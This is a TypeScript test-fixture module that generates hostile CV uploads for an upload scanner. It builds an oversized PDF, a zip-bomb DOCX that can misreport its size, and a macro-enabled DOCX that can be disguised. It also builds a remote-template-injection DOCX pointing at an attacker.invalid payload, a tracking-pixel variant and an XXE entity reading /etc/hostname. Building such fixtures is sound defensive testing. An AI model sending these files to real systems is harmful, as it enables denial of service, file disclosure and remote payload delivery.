import type { OpcParts } from './docx';
import { cvDocxParts, DOCM_MAIN_CONTENT_TYPE, DOCX_MAIN_CONTENT_TYPE, packOpc, replaceInPart } from './docx';
import { makeCompoundFile } from './ole';
import { ASHA_VERMA } from './persona';
import { deflateFilledEntry, rawZipEntry, writeRawZip } from './zip-raw';

// Hostile uploads. They are generated inside tests and never committed: some are large, and none of
// them should ever sit in a repository where a tool might open it by accident.

const RELATIONSHIPS = 'http://schemas.openxmlformats.org/officeDocument/2006/relationships';
const PACKAGE_RELATIONSHIPS = 'http://schemas.openxmlformats.org/package/2006/relationships';
const XML_DECLARATION = '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>\n';

function ashaParts(): OpcParts {
  return cvDocxParts(ASHA_VERMA, { skillsTable: true });
}

// ---------------------------------------------------------------------------------------------------

function oversizedPdfWithPadding(padding: number): Buffer {
  const content = 'BT /F1 12 Tf 72 720 Td (Synthetic oversized file) Tj ET';
  const objects: (string | null)[] = [
    '<< /Type /Catalog /Pages 2 0 R >>',
    '<< /Type /Pages /Kids [3 0 R] /Count 1 >>',
    '<< /Type /Page /Parent 2 0 R /MediaBox [0 0 595 842] /Contents 4 0 R /Resources << /Font << /F1 5 0 R >> >> >>',
    `<< /Length ${content.length} >>\nstream\n${content}\nendstream`,
    '<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>',
    null, // the padding: a stream object nothing refers to
  ];
  const parts: Buffer[] = [Buffer.from('%PDF-1.4\n%\xe2\xe3\xcf\xd3\n', 'latin1')];
  const offsets: number[] = [];
  let offset = parts[0]?.length ?? 0;
  const push = (part: Buffer): void => {
    parts.push(part);
    offset += part.length;
  };
  objects.forEach((body, index) => {
    offsets.push(offset);
    if (body !== null) {
      push(Buffer.from(`${index + 1} 0 obj\n${body}\nendobj\n`, 'latin1'));
      return;
    }
    push(Buffer.from(`${index + 1} 0 obj\n<< /Length ${padding} >>\nstream\n`, 'latin1'));
    push(Buffer.alloc(padding, 0x20));
    push(Buffer.from('\nendstream\nendobj\n', 'latin1'));
  });
  const xrefOffset = offset;
  const xref = offsets.map((value) => `${String(value).padStart(10, '0')} 00000 n \n`).join('');
  push(
    Buffer.from(
      `xref\n0 ${objects.length + 1}\n0000000000 65535 f \n${xref}` +
        `trailer\n<< /Size ${objects.length + 1} /Root 1 0 R >>\nstartxref\n${xrefOffset}\n%%EOF\n`,
      'latin1',
    ),
  );
  return Buffer.concat(parts);
}

/**
 * A well-formed one-page PDF that is exactly `bytes` long (the bulk is an unreferenced stream of
 * spaces), for the upload size limit: pass the limit plus one.
 */
export function makeOversizedPdf(bytes: number): Uint8Array {
  const minimum = oversizedPdfWithPadding(0).length;
  if (!Number.isInteger(bytes) || bytes < minimum) {
    throw new RangeError(`makeOversizedPdf needs an integer of at least ${minimum} bytes`);
  }
  // The padding length and the xref offset are printed as decimal numbers, so the overhead moves by a
  // few bytes with the size; a couple of corrections settle it.
  let padding = bytes - minimum;
  for (let attempt = 0; attempt < 8; attempt++) {
    const pdf = oversizedPdfWithPadding(padding);
    if (pdf.length === bytes) return new Uint8Array(pdf);
    padding += bytes - pdf.length;
  }
  throw new RangeError(`makeOversizedPdf cannot produce exactly ${bytes} bytes`);
}

// ---------------------------------------------------------------------------------------------------

export const ZIP_BOMB_DEFAULT_UNCOMPRESSED_BYTES = 300 * 1024 * 1024;

export interface ZipBombOptions {
  /** Real size of `word/document.xml` once inflated. Default 300 MiB. */
  uncompressedBytes?: number;
  /** Declare 4096 bytes in the ZIP headers instead of the truth, to defeat checks that trust them. */
  lieAboutSize?: boolean;
}

/**
 * A structurally valid DOCX whose `word/document.xml` inflates to hundreds of megabytes of spaces while
 * the archive stays a few hundred kilobytes. Built by streaming, so generating it needs little memory;
 * inflating it without a limit does not.
 */
export async function makeZipBombDocx(options: ZipBombOptions = {}): Promise<Uint8Array> {
  const total = options.uncompressedBytes ?? ZIP_BOMB_DEFAULT_UNCOMPRESSED_BYTES;
  const parts = ashaParts();
  const bomb = await deflateFilledEntry(
    'word/document.xml',
    total,
    `${XML_DECLARATION}<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">` +
      '<w:body><w:p><w:r><w:t xml:space="preserve">Asha Verma',
    '</w:t></w:r></w:p></w:body></w:document>',
  );
  if (options.lieAboutSize === true) bomb.declaredSize = 4096;
  return writeRawZip(
    [...parts].map(([name, data]) => (name === 'word/document.xml' ? bomb : rawZipEntry(name, data))),
  );
}

// ---------------------------------------------------------------------------------------------------

export interface MacroDocxOptions {
  /**
   * Keep the content types of an ordinary `.docx` and add no relationship: only the
   * `word/vbaProject.bin` part gives the macro project away.
   */
  disguised?: boolean;
}

/** Asha's CV as a macro-enabled document: a `.docm` main content type plus `word/vbaProject.bin`. */
export function makeMacroDocx(options: MacroDocxOptions = {}): Uint8Array {
  const parts = ashaParts();
  if (options.disguised !== true) {
    replaceInPart(parts, '[Content_Types].xml', DOCX_MAIN_CONTENT_TYPE, DOCM_MAIN_CONTENT_TYPE);
    replaceInPart(
      parts,
      '[Content_Types].xml',
      '<Default Extension="xml"',
      '<Default Extension="bin" ContentType="application/vnd.ms-office.vbaProject"/><Default Extension="xml"',
    );
    replaceInPart(
      parts,
      'word/_rels/document.xml.rels',
      '</Relationships>',
      '<Relationship Id="rId90" Type="http://schemas.microsoft.com/office/2006/relationships/vbaProject" Target="vbaProject.bin"/></Relationships>',
    );
  }
  // An empty compound file is enough: scanners must refuse the part without looking inside.
  parts.set(
    'word/vbaProject.bin',
    makeCompoundFile(new Map([['PROJECT', Buffer.from('ID="{00000000-0000-0000-0000-000000000000}"\r\n')]])),
  );
  return packOpc(parts);
}

/**
 * What Word writes for a password-protected document: not a ZIP at all but an OLE compound file with
 * the streams `EncryptionInfo` and `EncryptedPackage` (the payload here is filler, not ciphertext).
 */
export function makeOleEncryptedFile(): Uint8Array {
  return makeCompoundFile(
    new Map<string, Uint8Array>([
      ['EncryptionInfo', Buffer.from('0400040040000000', 'hex')], // version 4.4 (agile) and flags
      ['EncryptedPackage', Buffer.alloc(64, 0xa5)],
    ]),
  );
}

// ---------------------------------------------------------------------------------------------------

export const EXTERNAL_RELATIONSHIP_TARGETS = {
  attachedTemplate: 'https://templates.attacker.invalid/payload.dotm',
  image: 'https://tracker.attacker.invalid/pixel.png',
} as const;

export type ExternalRelationshipKind = keyof typeof EXTERNAL_RELATIONSHIP_TARGETS;

/**
 * Asha's CV with a relationship that makes Word fetch a remote resource when the file is opened:
 * `attachedTemplate` (remote template injection, declared in `word/_rels/settings.xml.rels`) or `image`
 * (a tracking pixel, declared in `word/_rels/document.xml.rels`). The hyperlinks of the ordinary CV are
 * external relationships too, but of the harmless `hyperlink` type.
 */
export function makeDocxWithExternalRelationship(
  kind: ExternalRelationshipKind = 'attachedTemplate',
): Uint8Array {
  const parts = ashaParts();
  const relationship = (id: string): string =>
    `<Relationship Id="${id}" Type="${RELATIONSHIPS}/${kind}" Target="${EXTERNAL_RELATIONSHIP_TARGETS[kind]}" TargetMode="External"/>`;

  if (kind === 'image') {
    replaceInPart(
      parts,
      'word/_rels/document.xml.rels',
      '</Relationships>',
      `${relationship('rId91')}</Relationships>`,
    );
    return packOpc(parts);
  }

  replaceInPart(
    parts,
    '[Content_Types].xml',
    '</Types>',
    '<Override PartName="/word/settings.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.settings+xml"/></Types>',
  );
  replaceInPart(
    parts,
    'word/_rels/document.xml.rels',
    '</Relationships>',
    `<Relationship Id="rId92" Type="${RELATIONSHIPS}/settings" Target="settings.xml"/></Relationships>`,
  );
  parts.set(
    'word/settings.xml',
    `${XML_DECLARATION}<w:settings xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:r="${RELATIONSHIPS}">` +
      '<w:attachedTemplate r:id="rId1"/></w:settings>',
  );
  parts.set(
    'word/_rels/settings.xml.rels',
    `${XML_DECLARATION}<Relationships xmlns="${PACKAGE_RELATIONSHIPS}">${relationship('rId1')}</Relationships>`,
  );
  return packOpc(parts);
}

/**
 * Asha's CV whose main part carries a document type declaration with an external entity (the classic
 * XXE shape) and uses that entity in the text. OPC parts must not contain a DTD at all.
 */
export function makeDocxWithDoctype(): Uint8Array {
  const parts = ashaParts();
  replaceInPart(
    parts,
    'word/document.xml',
    '<w:document ',
    '<!DOCTYPE w:document [<!ENTITY xxe SYSTEM "file:///etc/hostname">]>\n<w:document ',
  );
  replaceInPart(parts, 'word/document.xml', 'Asha Verma</w:t>', 'Asha Verma &xxe;</w:t>');
  return packOpc(parts);
}
